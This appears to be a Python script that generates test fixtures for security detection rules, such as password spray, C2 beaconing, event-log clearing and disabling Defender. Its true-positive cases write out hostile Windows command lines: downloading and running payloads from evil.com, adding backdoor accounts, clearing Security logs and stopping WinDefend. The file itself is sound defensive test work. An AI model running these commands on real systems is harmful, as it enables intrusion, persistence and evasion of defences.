#!/usr/bin/env python3
"""Generate scenario-based rule fixture JSONL files for all registered detection rules.

Each line is a complete scenario with:
  - scenario_id: unique id
  - kind: "tp" | "benign_near_miss" | "edge"
  - expected_alert: bool
  - events: list of raw event dicts that belong together

Each rule gets >=3 tp scenarios, >=3 benign_near_miss scenarios, >=1 edge scenario.
Output: tests/fixtures/rules/<rule_id>.jsonl
"""

from __future__ import annotations

import json
from datetime import datetime, timedelta, timezone
from pathlib import Path

FIXTURE_DIR = Path(__file__).resolve().parents[1] / "tests" / "fixtures" / "rules"
FIXTURE_DIR.mkdir(parents=True, exist_ok=True)

UTC = timezone.utc


def _iso(seconds_offset: int = 0, base: datetime | None = None) -> str:
    if base is None:
        base = datetime(2024, 1, 15, 10, 0, 0, tzinfo=UTC)
    return (base + timedelta(seconds=seconds_offset)).strftime("%Y-%m-%dT%H:%M:%SZ")


def _scenario(
    scenario_id: str, kind: str, expected_alert: bool, events: list[dict]
) -> dict:
    return {
        "scenario_id": scenario_id,
        "kind": kind,
        "expected_alert": expected_alert,
        "events": events,
    }


def _event(
    event_id: str,
    rule_id: str,
    timestamp: str,
    process_name: str | None = None,
    command_line: str | None = None,
    ppid: int | None = None,
    pid: int | None = None,
    host: str = "host-1",
    user: str = "user-1",
    event_type: str = "process.create",
    source_address: str | None = None,
    outcome: str | None = None,
    remote_address: str | None = None,
    remote_port: int | None = None,
    protocol: str = "tcp",
) -> dict:
    raw: dict = {
        "event_id": event_id,
        "timestamp": timestamp,
        "event_type": event_type,
        "user": user,
        "host": host,
        "process": {},
    }
    if process_name is not None:
        raw["process"]["name"] = process_name
        raw["process"]["pid"] = pid or 1000
        raw["process"]["ppid"] = ppid
        raw["process"]["command_line"] = command_line
        raw["process"]["user"] = user
    if source_address is not None:
        raw["source_address"] = source_address
    if outcome is not None:
        raw["authentication"] = {
            "outcome": outcome,
            "username": user,
            "source_address": source_address,
        }
    if remote_address is not None:
        raw["network"] = {
            "direction": "outbound",
            "remote_address": remote_address,
            "remote_port": remote_port or 443,
            "protocol": protocol,
        }
    return raw


def _write(rule_id: str, scenarios: list[dict]) -> None:
    path = FIXTURE_DIR / f"{rule_id}.jsonl"
    with open(path, "w") as fh:
        for sc in scenarios:
            fh.write(json.dumps(sc) + "\n")
    tp = sum(1 for s in scenarios if s["kind"] == "tp")
    benign = sum(1 for s in scenarios if s["kind"] == "benign_near_miss")
    edge = sum(1 for s in scenarios if s["kind"] == "edge")
    print(
        f"  {path.name}: {len(scenarios)} scenarios (TP={tp}, benign={benign}, edge={edge})"
    )


base = datetime(2024, 1, 15, 10, 0, 0, tzinfo=UTC)

# ── FailedLoginBurstRule ──────────────────────────────────────────────────
rule_id = "sentinelforge.detection.failed_login_burst"
scenarios = []
# TP: several bursts for one user (two separate bursts in one scenario group)
for i in range(3):
    events = [
        _event(
            f"evt-failed-login-tp-{i}-{j}",
            rule_id,
            _iso(j * 20, base),
            process_name="sshd",
            host="host-1",
            user="admin",
            event_type="auth.login.failure",
            source_address="203.0.113.45",
            outcome="failure",
        )
        for j in range(6)
    ]
    # Add a second burst from the same user 200s later
    events.extend(
        [
            _event(
                f"evt-failed-login-tp-{i}-{j + 10}",
                rule_id,
                _iso(200 + j * 20, base),
                process_name="sshd",
                host="host-1",
                user="admin",
                event_type="auth.login.failure",
                source_address="203.0.113.45",
                outcome="failure",
            )
            for j in range(6)
        ]
    )
    scenarios.append(_scenario(f"failed_login_burst-tp-{i}", "tp", True, events))
# TP: near-threshold burst (exactly 5 failures)
for i in range(3):
    events = [
        _event(
            f"evt-failed-login-tp-thresh-{i}-{j}",
            rule_id,
            _iso((i + 10) * 100 + j * 30, base),
            process_name="sshd",
            host="host-1",
            user="admin",
            event_type="auth.login.failure",
            source_address="203.0.113.50",
            outcome="failure",
        )
        for j in range(5)
    ]
    scenarios.append(_scenario(f"failed_login_burst-tp-thresh-{i}", "tp", True, events))
# Benign near-miss: only 4 failures (below threshold)
for i in range(3):
    events = [
        _event(
            f"evt-failed-login-benign-{i}-{j}",
            rule_id,
            _iso((i + 10) * 300 + j * 60, base),
            process_name="sshd",
            host="host-1",
            user="admin",
            event_type="auth.login.failure",
            source_address=f"10.0.1.{50 + i}",  # different source per scenario
            outcome="failure",
        )
        for j in range(4)
    ]
    scenarios.append(
        _scenario(f"failed_login_burst-benign-{i}", "benign_near_miss", False, events)
    )
# Benign near-miss: 6 failures but spread over 10 minutes (exceeds window)
events = []
for j in range(6):
    events.append(
        _event(
            f"evt-failed-login-benign-spread-{j}",
            rule_id,
            _iso(j * 120, base),
            process_name="sshd",
            host="host-1",
            user="admin",
            event_type="auth.login.failure",
            source_address="203.0.113.60",
            outcome="failure",
        )
    )
scenarios.append(
    _scenario(
        "failed_login_burst-benign-spread",
        "benign_near_miss",
        False,
        events,
    )
)
# Edge: missing authentication info
scenarios.append(
    _scenario(
        "failed_login_burst-edge-1",
        "edge",
        False,
        [
            _event(
                "evt-failed-login-edge-1",
                rule_id,
                _iso(0, base),
                process_name="sshd",
                host="host-1",
                user="admin",
            )
        ],
    )
)
# Edge: exactly at threshold (5 failures = threshold, should alert)
events = [
    _event(
        f"evt-failed-login-edge-thresh-{j}",
        rule_id,
        _iso(j * 30, base),
        process_name="sshd",
        host="host-1",
        user="admin",
        event_type="auth.login.failure",
        source_address="203.0.113.45",
        outcome="failure",
    )
    for j in range(5)
]
scenarios.append(_scenario("failed_login_burst-edge-threshold", "edge", True, events))
_write(rule_id, scenarios)

# ── PasswordSprayRule ─────────────────────────────────────────────────────
rule_id = "sentinelforge.detection.password_spray"
scenarios = []
for i in range(3):
    events = [
        _event(
            f"evt-password-spray-tp-{i}-{j}",
            rule_id,
            _iso(j * 10, base),
            process_name="sshd",
            host="host-1",
            user=f"user{j:03d}",
            event_type="auth.login.failure",
            source_address="203.0.113.99",
            outcome="failure",
        )
        for j in range(8)
    ]
    scenarios.append(_scenario(f"password_spray-tp-{i}", "tp", True, events))
for i in range(3):
    events = [
        _event(
            f"evt-password-spray-benign-{i}-{j}",
            rule_id,
            _iso((i + 10) * 60 + j * 30, base),
            process_name="sshd",
            host="host-1",
            user="admin",
            event_type="auth.login.failure",
            source_address="10.0.1.50",
            outcome="failure",
        )
        for j in range(3)
    ]
    scenarios.append(
        _scenario(f"password_spray-benign-{i}", "benign_near_miss", False, events)
    )
scenarios.append(
    _scenario(
        "password_spray-edge-1",
        "edge",
        False,
        [
            _event(
                "evt-password-spray-edge-1",
                rule_id,
                _iso(0, base),
                process_name="sshd",
                host="host-1",
                user="admin",
            )
        ],
    )
)
_write(rule_id, scenarios)

# ── SuspiciousPowerShellRule ──────────────────────────────────────────────
rule_id = "sentinelforge.detection.suspicious_powershell"
scenarios = []
ps_tp_cmds = [
    "powershell.exe -EncodedCommand U2V0LUV4ZWN1dGlvblBvbGljeSBFeGVjdXRpb24=",
    "powershell.exe -Hidden -ExecutionPolicy Bypass",
    'powershell.exe -Command "Invoke-WebRequest http://evil.com/s.bin -OutFile s.bin; Start-Process s.bin"',
]
for i, cmd in enumerate(ps_tp_cmds):
    scenarios.append(
        _scenario(
            f"suspicious_powershell-tp-{i}",
            "tp",
            True,
            [
                _event(
                    f"evt-powershell-tp-{i}",
                    rule_id,
                    _iso(i * 60, base),
                    process_name="powershell.exe",
                    command_line=cmd,
                    host="host-1",
                    user="admin",
                )
            ],
        )
    )
ps_benign_cmds = [
    "powershell.exe -Command Get-Process",
    "powershell.exe -Command Get-Service",
    "powershell.exe -Command Get-Content C:\\\\temp\\\\log.txt",
]
for i, cmd in enumerate(ps_benign_cmds):
    scenarios.append(
        _scenario(
            f"suspicious_powershell-benign-{i}",
            "benign_near_miss",
            False,
            [
                _event(
                    f"evt-powershell-benign-{i}",
                    rule_id,
                    _iso((i + 10) * 60, base),
                    process_name="powershell.exe",
                    command_line=cmd,
                    host="host-1",
                    user="admin",
                )
            ],
        )
    )
scenarios.append(
    _scenario(
        "suspicious_powershell-edge-1",
        "edge",
        False,
        [
            _event(
                "evt-powershell-edge-1",
                rule_id,
                _iso(0, base),
                process_name="powershell.exe",
                command_line=None,
                host="host-1",
                user="admin",
            )
        ],
    )
)
_write(rule_id, scenarios)

# ── SuspiciousProcessTreeRule (needs parent+child) ────────────────────────
rule_id = "sentinelforge.detection.suspicious_processtree"
scenarios = []
# TP: suspicious parent -> powershell (matches DEFAULT_SUSPICIOUS_RELATIONSHIPS)
for i, (parent, child_cmd) in enumerate(
    [
        (
            "WINWORD.EXE",
            "powershell.exe -Command IEX(New-Object Net.WebClient).DownloadString('http://evil.com/p.ps1')",
        ),
        ("EXCEL.EXE", "powershell.exe -enc SQBFAFgA"),
        ("MSHTA.EXE", "powershell.exe -Command Get-Process"),
    ]
):
    events = [
        _event(
            f"evt-processtree-tp-{i}-parent",
            rule_id,
            _iso(i * 120, base),
            process_name=parent,
            command_line=None,
            host="host-1",
            user="admin",
            pid=1000 + i,
        ),
        _event(
            f"evt-processtree-tp-{i}-child",
            rule_id,
            _iso(i * 120 + 1, base),
            process_name="powershell.exe",
            command_line=child_cmd,
            ppid=1000 + i,
            pid=2000 + i,
            host="host-1",
            user="admin",
        ),
    ]
    scenarios.append(_scenario(f"suspicious_processtree-tp-{i}", "tp", True, events))
# Benign near-miss: normal parent-child
for i, (parent, child) in enumerate(
    [
        ("explorer.exe", "notepad.exe"),
        ("chrome.exe", "conhost.exe"),
        ("svchost.exe", "dwm.exe"),
    ]
):
    events = [
        _event(
            f"evt-processtree-benign-{i}-parent",
            rule_id,
            _iso((i + 10) * 120, base),
            process_name=parent,
            command_line=None,
            host="host-1",
            user="admin",
            pid=3000 + i,
        ),
        _event(
            f"evt-processtree-benign-{i}-child",
            rule_id,
            _iso((i + 10) * 120 + 1, base),
            process_name=child,
            command_line=child,
            ppid=3000 + i,
            pid=4000 + i,
            host="host-1",
            user="admin",
        ),
    ]
    scenarios.append(
        _scenario(
            f"suspicious_processtree-benign-{i}", "benign_near_miss", False, events
        )
    )
# Edge: child without parent context
scenarios.append(
    _scenario(
        "suspicious_processtree-edge-1",
        "edge",
        False,
        [
            _event(
                "evt-processtree-edge-1",
                rule_id,
                _iso(0, base),
                process_name="powershell.exe",
                command_line="powershell.exe -Command Get-Date",
                ppid=None,
                pid=9999,
                host="host-1",
                user="admin",
            )
        ],
    )
)
_write(rule_id, scenarios)

# ── WindowsCommandShellRule (needs parent+child) ──────────────────────────
rule_id = "sentinelforge.detection.windows_command_shell"
scenarios = []
# TP: suspicious parent -> cmd.exe with suspicious command
for i, (parent, cmd) in enumerate(
    [
        ("WINWORD.EXE", "cmd.exe /c powershell.exe -enc SQBFAFgA"),
        ("EXCEL.EXE", "cmd.exe /c certutil -urlcache -f http://evil.com/p.exe p.exe"),
        ("OUTLOOK.EXE", "cmd.exe /c bitsadmin /transfer http://evil.com/p.exe p.exe"),
    ]
):
    events = [
        _event(
            f"evt-windows_command_shell-tp-{i}-parent",
            rule_id,
            _iso(i * 120, base),
            process_name=parent,
            command_line=None,
            host="host-1",
            user="admin",
            pid=5000 + i,
        ),
        _event(
            f"evt-windows_command_shell-tp-{i}-child",
            rule_id,
            _iso(i * 120 + 1, base),
            process_name="cmd.exe",
            command_line=cmd,
            ppid=5000 + i,
            pid=6000 + i,
            host="host-1",
            user="admin",
        ),
    ]
    scenarios.append(_scenario(f"windows_command_shell-tp-{i}", "tp", True, events))
# Benign near-miss: normal parent -> cmd.exe with benign command
for i, (parent, cmd) in enumerate(
    [
        ("explorer.exe", "cmd.exe /c dir"),
        ("svchost.exe", "cmd.exe /c ipconfig"),
        ("services.exe", "cmd.exe /c echo hello"),
    ]
):
    events = [
        _event(
            f"evt-windows_command_shell-benign-{i}-parent",
            rule_id,
            _iso((i + 10) * 120, base),
            process_name=parent,
            command_line=None,
            host="host-1",
            user="admin",
            pid=7000 + i,
        ),
        _event(
            f"evt-windows_command_shell-benign-{i}-child",
            rule_id,
            _iso((i + 10) * 120 + 1, base),
            process_name="cmd.exe",
            command_line=cmd,
            ppid=7000 + i,
            pid=8000 + i,
            host="host-1",
            user="admin",
        ),
    ]
    scenarios.append(
        _scenario(
            f"windows_command_shell-benign-{i}", "benign_near_miss", False, events
        )
    )
# Edge: cmd.exe without parent context
scenarios.append(
    _scenario(
        "windows_command_shell-edge-1",
        "edge",
        False,
        [
            _event(
                "evt-windows_command_shell-edge-1",
                rule_id,
                _iso(0, base),
                process_name="cmd.exe",
                command_line=None,
                ppid=None,
                pid=9999,
                host="host-1",
                user="admin",
            )
        ],
    )
)
_write(rule_id, scenarios)

# ── C2BeaconRule (needs 6+ periodic connections) ──────────────────────────
rule_id = "sentinelforge.detection.c2_beacon"
scenarios = []
# TP: 6 periodic connections to same external IP (min_connections=6)
for i in range(3):
    events = [
        _event(
            f"evt-c2_beacon-tp-{i}-{j}",
            rule_id,
            _iso(j * 300, base),
            process_name="svchost.exe",
            command_line=None,
            host="host-1",
            user="SYSTEM",
            event_type="network.connection",
            remote_address="203.0.113.88",
            remote_port=443,
        )
        for j in range(6)
    ]
    scenarios.append(_scenario(f"c2_beacon-tp-{i}", "tp", True, events))
# Benign near-miss: only 3 connections (below min_connections=6)
for i in range(3):
    events = [
        _event(
            f"evt-c2_beacon-benign-{i}-{j}",
            rule_id,
            _iso((i + 10) * 300 + j * 300, base),
            process_name="svchost.exe",
            command_line=None,
            host="host-1",
            user="SYSTEM",
            event_type="network.connection",
            remote_address="203.0.113.88",
            remote_port=443,
        )
        for j in range(3)
    ]
    scenarios.append(
        _scenario(f"c2_beacon-benign-{i}", "benign_near_miss", False, events)
    )
# Edge: missing remote_address
scenarios.append(
    _scenario(
        "c2_beacon-edge-1",
        "edge",
        False,
        [
            _event(
                "evt-c2_beacon-edge-1",
                rule_id,
                _iso(0, base),
                process_name="svchost.exe",
                command_line=None,
                host="host-1",
                user="SYSTEM",
                event_type="network.connection",
            )
        ],
    )
)
_write(rule_id, scenarios)

# ── ScheduledTaskRule ─────────────────────────────────────────────────────
rule_id = "sentinelforge.detection.scheduled_task"
scenarios = []
# TP: schtasks /create with suspicious indicators
schtasks_tp = [
    'schtasks.exe /create /tn "SystemUpdate" /tr "C:\\\\temp\\\\payload.exe" /sc daily /st 09:00 /ru SYSTEM',
    "schtasks /create /tn UpdateTask /tr powershell.exe -enc SQBFAFgA /sc onstart /ru SYSTEM",
    'schtasks.exe /create /tn "AdobeFlashUpdate" /tr "C:\\\\Windows\\\\Temp\\\\update.exe" /sc ONSTART /mo 30',
]
for i, cmd in enumerate(schtasks_tp):
    scenarios.append(
        _scenario(
            f"scheduled_task-tp-{i}",
            "tp",
            True,
            [
                _event(
                    f"evt-scheduled_task-tp-{i}",
                    rule_id,
                    _iso(i * 60, base),
                    process_name="schtasks.exe",
                    command_line=cmd,
                    host="host-1",
                    user="admin",
                )
            ],
        )
    )
# Benign near-miss: schtasks /query (read-only)
schtasks_benign = [
    'schtasks /query /tn "SystemUpdate"',
    'schtasks /end /tn "AdobeUpdate"',
    'schtasks /run /tn "GoogleUpdate"',
]
for i, cmd in enumerate(schtasks_benign):
    scenarios.append(
        _scenario(
            f"scheduled_task-benign-{i}",
            "benign_near_miss",
            False,
            [
                _event(
                    f"evt-scheduled_task-benign-{i}",
                    rule_id,
                    _iso((i + 10) * 60, base),
                    process_name="schtasks.exe",
                    command_line=cmd,
                    host="host-1",
                    user="admin",
                )
            ],
        )
    )
# Edge: missing command_line
scenarios.append(
    _scenario(
        "scheduled_task-edge-1",
        "edge",
        False,
        [
            _event(
                "evt-scheduled_task-edge-1",
                rule_id,
                _iso(0, base),
                process_name="schtasks.exe",
                command_line=None,
                host="host-1",
                user="admin",
            )
        ],
    )
)
_write(rule_id, scenarios)

# ── LocalAccountCreationRule ──────────────────────────────────────────────
rule_id = "sentinelforge.detection.local_account_creation"
scenarios = []
# TP: net user /add
net_tp = [
    "net user attacker Password123 /add",
    "net1 user backdoor P@ssw0rd /add /comment:admin",
    "net user eviladmin Str0ngPass! /add /expires:never /active:yes",
]
for i, cmd in enumerate(net_tp):
    scenarios.append(
        _scenario(
            f"local_account_creation-tp-{i}",
            "tp",
            True,
            [
                _event(
                    f"evt-local_account_creation-tp-{i}",
                    rule_id,
                    _iso(i * 60, base),
                    process_name="net.exe",
                    command_line=cmd,
                    host="host-1",
                    user="admin",
                )
            ],
        )
    )
# Benign near-miss: net user (read-only/query)
net_benign = [
    "net user jdoe",
    "net user olduser /delete",
    "net user /domain",
]
for i, cmd in enumerate(net_benign):
    scenarios.append(
        _scenario(
            f"local_account_creation-benign-{i}",
            "benign_near_miss",
            False,
            [
                _event(
                    f"evt-local_account_creation-benign-{i}",
                    rule_id,
                    _iso((i + 10) * 60, base),
                    process_name="net.exe",
                    command_line=cmd,
                    host="host-1",
                    user="admin",
                )
            ],
        )
    )
# Edge: missing command_line
scenarios.append(
    _scenario(
        "local_account_creation-edge-1",
        "edge",
        False,
        [
            _event(
                "evt-local_account_creation-edge-1",
                rule_id,
                _iso(0, base),
                process_name="net.exe",
                command_line=None,
                host="host-1",
                user="admin",
            )
        ],
    )
)
_write(rule_id, scenarios)

# ── EventLogClearingRule ──────────────────────────────────────────────────
rule_id = "sentinelforge.detection.event_log_clearing"
scenarios = []
# TP: wevtutil cl <log>
wevt_tp = [
    "wevtutil cl Security",
    "wevtutil cl System",
    "wevtutil cl Application",
]
for i, cmd in enumerate(wevt_tp):
    scenarios.append(
        _scenario(
            f"event_log_clearing-tp-{i}",
            "tp",
            True,
            [
                _event(
                    f"evt-event_log_clearing-tp-{i}",
                    rule_id,
                    _iso(i * 60, base),
                    process_name="wevtutil.exe",
                    command_line=cmd,
                    host="host-1",
                    user="admin",
                )
            ],
        )
    )
# Benign near-miss: wevtutil el / qe / gl (read-only)
wevt_benign = [
    "wevtutil el",
    "wevtutil qe Security /c:10 /f:text",
    "wevtutil gl Security",
    "wevtutil cl",  # clear without log name — malformed, not log clearing
]
for i, cmd in enumerate(wevt_benign):
    scenarios.append(
        _scenario(
            f"event_log_clearing-benign-{i}",
            "benign_near_miss",
            False,
            [
                _event(
                    f"evt-event_log_clearing-benign-{i}",
                    rule_id,
                    _iso((i + 10) * 60, base),
                    process_name="wevtutil.exe",
                    command_line=cmd,
                    host="host-1",
                    user="admin",
                )
            ],
        )
    )
# Edge: missing command_line
scenarios.append(
    _scenario(
        "event_log_clearing-edge-1",
        "edge",
        False,
        [
            _event(
                "evt-event_log_clearing-edge-1",
                rule_id,
                _iso(0, base),
                process_name="wevtutil.exe",
                command_line=None,
                host="host-1",
                user="admin",
            )
        ],
    )
)
_write(rule_id, scenarios)

# ── DisableDefenderRule ───────────────────────────────────────────────────
rule_id = "sentinelforge.detection.disable_defender"
scenarios = []
# TP: powershell Set-MpPreference, sc stop, net stop
defender_tp = [
    'powershell.exe -ExecutionPolicy Bypass -Command "Set-MpPreference -DisableRealtimeMonitoring $true"',
    "sc stop WinDefend",
    "net stop WinDefend",
]
for i, cmd in enumerate(defender_tp):
    scenarios.append(
        _scenario(
            f"disable_defender-tp-{i}",
            "tp",
            True,
            [
                _event(
                    f"evt-disable_defender-tp-{i}",
                    rule_id,
                    _iso(i * 60, base),
                    process_name=cmd.split()[0],
                    command_line=cmd,
                    host="host-1",
                    user="admin",
                )
            ],
        )
    )
# Benign near-miss: query/start (not disable)
defender_benign = [
    "powershell.exe -Command Get-MpPreference",
    "sc query WinDefend",
    "net start WinDefend",
]
for i, cmd in enumerate(defender_benign):
    scenarios.append(
        _scenario(
            f"disable_defender-benign-{i}",
            "benign_near_miss",
            False,
            [
                _event(
                    f"evt-disable_defender-benign-{i}",
                    rule_id,
                    _iso((i + 10) * 60, base),
                    process_name=cmd.split()[0],
                    command_line=cmd,
                    host="host-1",
                    user="admin",
                )
            ],
        )
    )
# Edge: missing command_line
scenarios.append(
    _scenario(
        "disable_defender-edge-1",
        "edge",
        False,
        [
            _event(
                "evt-disable_defender-edge-1",
                rule_id,
                _iso(0, base),
                process_name="powershell.exe",
                command_line=None,
                host="host-1",
                user="admin",
            )
        ],
    )
)
_write(rule_id, scenarios)

# ── LolbinProxyExecutionRule ──────────────────────────────────────────────
rule_id = "sentinelforge.detection.lolbin_proxy_execution"
scenarios = []
# TP: mshta with remote URL, rundll32 with DllRegisterServer, regsvr32 with remote scriptlet
lolbin_tp = [
    "mshta.exe http://evil.com/payload.hta",
    "rundll32.exe C:\\\\temp\\\\payload.dll,DllRegisterServer",
    "regsvr32.exe /s /n /u /i:http://evil.com/sct.sct scrobj.dll",
]
for i, cmd in enumerate(lolbin_tp):
    scenarios.append(
        _scenario(
            f"lolbin_proxy_execution-tp-{i}",
            "tp",
            True,
            [
                _event(
                    f"evt-lolbin_proxy_execution-tp-{i}",
                    rule_id,
                    _iso(i * 60, base),
                    process_name=cmd.split()[0],
                    command_line=cmd,
                    host="host-1",
                    user="admin",
                )
            ],
        )
    )
# Benign near-miss: legitimate lolbin usage without suspicious indicators
lolbin_benign = [
    "mshta.exe",  # no args - no indicators match
    "rundll32.exe shell32.dll,Control_RunDLL",  # no dll_entry/remote_dll/scriptlet match
    "regsvr32.exe",  # no args - no indicators match
]
for i, cmd in enumerate(lolbin_benign):
    scenarios.append(
        _scenario(
            f"lolbin_proxy_execution-benign-{i}",
            "benign_near_miss",
            False,
            [
                _event(
                    f"evt-lolbin_proxy_execution-benign-{i}",
                    rule_id,
                    _iso((i + 10) * 60, base),
                    process_name=cmd.split()[0],
                    command_line=cmd if len(cmd.split()) > 1 else None,
                    host="host-1",
                    user="admin",
                )
            ],
        )
    )
# Edge: missing command_line
scenarios.append(
    _scenario(
        "lolbin_proxy_execution-edge-1",
        "edge",
        False,
        [
            _event(
                "evt-lolbin_proxy_execution-edge-1",
                rule_id,
                _iso(0, base),
                process_name="mshta.exe",
                command_line=None,
                host="host-1",
                user="admin",
            )
        ],
    )
)
_write(rule_id, scenarios)

print(f"\nAll scenario fixture files written to {FIXTURE_DIR}")
for f in sorted(FIXTURE_DIR.glob("*.jsonl")):
    print(f"  {f.name}")
